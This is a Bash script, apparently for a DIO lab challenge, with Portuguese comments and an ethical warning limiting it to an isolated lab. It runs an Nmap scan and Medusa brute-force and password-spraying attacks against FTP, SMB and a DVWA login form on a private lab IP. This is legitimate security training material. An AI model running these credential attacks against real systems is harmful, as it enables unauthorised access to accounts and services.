#!/usr/bin/env bash
# =============================================================================
# Script de Comandos do Laboratório - Desafio DIO Medusa Brute Force
# AVISO ÉTICO: Uso exclusivo em laboratório isolado (ex: VirtualBox Host-Only)
# =============================================================================

TARGET_IP="192.168.56.102"
USERS="../wordlists/users.txt"
PASSWORDS="../wordlists/passwords.txt"

echo "[+] Iniciando reconhecimento com Nmap em ${TARGET_IP}..."
nmap -sV -p 21,80,445 ${TARGET_IP}

echo "[+] Cenário 1: Força Bruta em FTP"
medusa -h ${TARGET_IP} -U ${USERS} -P ${PASSWORDS} -M ftp -t 4

echo "[+] Cenário 2: Força Bruta em Formulário Web (DVWA)"
# Exemplo com medusa para HTTP POST (ajuste os parâmetros conforme o formulário do DVWA)
# medusa -h ${TARGET_IP} -U ${USERS} -P ${PASSWORDS} -M http -m URL:"/dvwa/vulnerabilities/brute/" -m Form:"username=^USER^&password=^PASS^&Login=Login"

echo "[+] Cenário 3: Password Spraying / Força Bruta em SMB"
medusa -h ${TARGET_IP} -U ${USERS} -P ${PASSWORDS} -M smbnt -t 4
